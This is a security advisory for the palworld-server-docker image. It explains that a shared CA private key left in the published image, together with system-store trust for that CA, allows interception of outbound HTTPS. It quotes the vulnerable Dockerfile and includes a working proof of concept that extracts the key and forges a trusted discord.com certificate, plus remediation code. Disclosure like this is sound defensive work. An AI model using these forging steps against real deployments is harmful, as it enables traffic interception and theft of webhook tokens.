# Shared CA private key shipped in the public image and trusted by the system store allows TLS interception

**Ecosystem / package:** Docker image `thijsvanloef/palworld-server-docker` (GitHub: `thijsvanloef/palworld-server-docker`)  
**Affected versions:** `>= 1.4.0, <= 2.8.2`  
**Patched versions:** `2.8.3`  
**Severity:** Medium, CVSS 3.1 **6.5** `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:L/A:N`  
**Weakness:** CWE-321 (Use of Hard-coded Cryptographic Key), CWE-295 (Improper Certificate Validation)  
**Advisory:** [GHSA-52g8-vc62-73rp](https://github.com/thijsvanloef/palworld-server-docker/security/advisories/GHSA-52g8-vc62-73rp)  
**CVE:** Pending (requested by the maintainer on 2026-12-23)  
**Reporter:** Pakin Kornthamonphokin  

---

## Summary

The image build generates a certificate authority for the COMMUNITY/AUTO_PAUSE proxy and leaves its private key in the published image. It also installs the matching certificate into the container's system trust store. Every container started from a given published image therefore trusts the same CA, and anyone can read that CA's private key with `docker pull`. A network attacker who is on-path for the container's egress can issue a valid-looking certificate for any hostname, such as `discord.com`, and intercept or alter the container's outbound HTTPS traffic. The trust is installed whether or not `COMMUNITY` is enabled.

## Details

`Dockerfile` lines 265-272 (release 2.8.1):

```dockerfile
RUN mkdir -p /home/steam/.mitmproxy && \
    openssl genrsa -out ca.key 2048 && \
    openssl req -x509 -new -nodes -key ca.key -sha256 -days 3650 -out ca.crt -addext keyUsage=critical,keyCertSign -subj "/CN=rootca" && \
    cat ca.key ca.crt > /home/steam/.mitmproxy/mitmproxy-ca.pem && \
    chown -R steam:steam /home/steam/.mitmproxy && \
    rm ca.key && \
    mv ca.crt /usr/local/share/ca-certificates/mitmproxy.crt && \
    update-ca-certificates
```

- Line 268 copies the private key into `/home/steam/.mitmproxy/mitmproxy-ca.pem`, which stays in the final image (mode 0644). The `rm ca.key` on line 270 does not help, because the key is already inside the PEM.
- Line 271-272 adds the CA to `/etc/ssl/certs/ca-certificates.crt`, which `curl`, Python, OpenSSL and every other TLS client in the container use by default.
- The key is generated once, at build time. Every deployment of the same image tag shares it.
- In addition, `scripts/autopause/community/init.sh:15` runs the proxy with `--ssl-insecure`, which turns off upstream certificate verification for traffic that goes through the proxy.

Outbound TLS that relies on this trust store includes the Discord webhook calls in `scripts/discord.sh:85`. The webhook URL path contains the webhook token, so an interceptor can capture the token and then post to the operator's Discord channel.

Checked image: `thijsvanloef/palworld-server-docker:v2.8.1` (built 2026-10-23, `latest` at the time of the report). Release 2.8.2 is affected as well:

```text
$ docker run --rm --entrypoint sh thijsvanloef/palworld-server-docker:v2.8.1 -c \
    'head -1 /home/steam/.mitmproxy/mitmproxy-ca.pem; ls -l /etc/ssl/certs | grep mitm'
-----BEGIN PRIVATE KEY-----
lrwxrwxrwx 1 root root 13 0eeb4864.0 -> mitmproxy.pem
lrwxrwxrwx 1 root root 46 mitmproxy.pem -> /usr/local/share/ca-certificates/mitmproxy.crt
```

## Proof of concept

The following runs entirely inside one local container, on loopback. It signs a leaf certificate for `discord.com` with the key shipped in the image, serves it on `127.0.0.1:8443`, and then makes a normal `curl` request without `-k`.

```bash
docker run --rm --entrypoint bash thijsvanloef/palworld-server-docker:v2.8.1 -c '
cd /tmp
openssl pkey -in /home/steam/.mitmproxy/mitmproxy-ca.pem -out ca.key
openssl x509 -in /home/steam/.mitmproxy/mitmproxy-ca.pem -out ca.crt
openssl req -new -newkey rsa:2048 -nodes -keyout leaf.key -subj "/CN=discord.com" -out leaf.csr 2>/dev/null
printf "subjectAltName=DNS:discord.com\n" > ext
openssl x509 -req -in leaf.csr -CA ca.crt -CAkey ca.key -CAcreateserial -days 2 -extfile ext -out leaf.crt 2>/dev/null
( printf "HTTP/1.1 200 OK\r\nContent-Length: 18\r\n\r\nFAKE discord.com\r\n" \
    | timeout 10 openssl s_server -quiet -accept 8443 -cert leaf.crt -key leaf.key >/dev/null 2>&1 & )
sleep 1
curl -sS --resolve discord.com:8443:127.0.0.1 https://discord.com:8443/api/webhooks/123/TOKEN
echo " <- curl exit=$? (default trust store, no -k)"'
```

Output:

```text
FAKE discord.com
 <- curl exit=0 (default trust store, no -k)
```

`curl` accepted the forged `discord.com` certificate. A real attacker would do the same from an on-path position (shared LAN or Wi-Fi, a hostile upstream network, or DNS spoofing), using the key taken from the public image.

## Impact

- Interception and modification of the container's outbound HTTPS traffic, including the Discord webhook URL and token, and anything else that relies on the system trust store.
- With `COMMUNITY=true`, `--ssl-insecure` additionally means that the proxy does not verify the upstream server, so no key is needed at all to intercept the proxied traffic.
- The attacker needs no credentials, only a network position on the container's egress path (which is why AC is High).

## Remediation

Fixed in release 2.8.3 ([#1010](https://github.com/thijsvanloef/palworld-server-docker/pull/1010)). Update to 2.8.3 or later and recreate existing containers. The changes recommended in the original report were:

1. Do not generate the CA at build time. Remove the block at `Dockerfile:265-272`.
2. Generate a CA per installation at first start, only when `COMMUNITY=true` and `AUTO_PAUSE_ENABLED=true`, with the key readable only by the proxy user:

```bash
# scripts/autopause/community/init.sh, before launching mitmdump
CA_DIR=/palworld/.mitmproxy
if [ ! -s "$CA_DIR/mitmproxy-ca.pem" ]; then
    install -d -m 700 -o steam -g steam "$CA_DIR"
    ( umask 077
      openssl req -x509 -newkey rsa:2048 -nodes -days 825 -subj "/CN=palworld-local-ca" \
          -addext keyUsage=critical,keyCertSign -keyout "$CA_DIR/ca.key" -out "$CA_DIR/ca.crt"
      cat "$CA_DIR/ca.key" "$CA_DIR/ca.crt" > "$CA_DIR/mitmproxy-ca.pem"
      rm -f "$CA_DIR/ca.key" )
    chown steam:steam "$CA_DIR"/*
fi
cp "$CA_DIR/ca.crt" /usr/local/share/ca-certificates/palworld-local.crt && update-ca-certificates
MITMPROXY_OPTIONS+=("--set" "confdir=$CA_DIR")
```

3. Remove `--ssl-insecure` from `MITMPROXY_OPTIONS` (`scripts/autopause/community/init.sh:15`), so the proxy verifies `api.palworldgames.com`.
4. Because the key in every release from 1.4.0 to 2.8.2 is public, users should be told to update and recreate their containers. Old images keep trusting the leaked CA.

## Fix verification

The fix was checked by reading the 2.8.3 source and the build history of the published image. The PoC was not re-run against 2.8.3.

- The CA generation block is gone from the `Dockerfile`, and the build history of the published `v2.8.3` amd64 image contains no CA generation step. The `v2.8.1` and `v2.8.2` images both do.
- `scripts/autopause/community/init.sh` now creates a CA per installation at first start, only when the community proxy is used, and stores it with mode 0600.
- `--ssl-insecure` is no longer passed to the proxy.

## Disclosure timeline

Dates are in UTC.

| Date | Event |
|---|---|
| 2026-12-07 | Reported to the maintainer through a private GitHub security advisory. |
| 2026-12-13 | Release 2.8.2 published, still affected. |
| 2026-12-14 | Reporter confirmed 2.8.2 as affected and updated the version range. |
| 2026-12-19 | Release 2.8.3 published with the fix. |
| 2026-12-23 | Maintainer accepted the report, requested a CVE and published the advisory. |

## Credit

Discovered and reported by **Pakin Kornthamonphokin**.
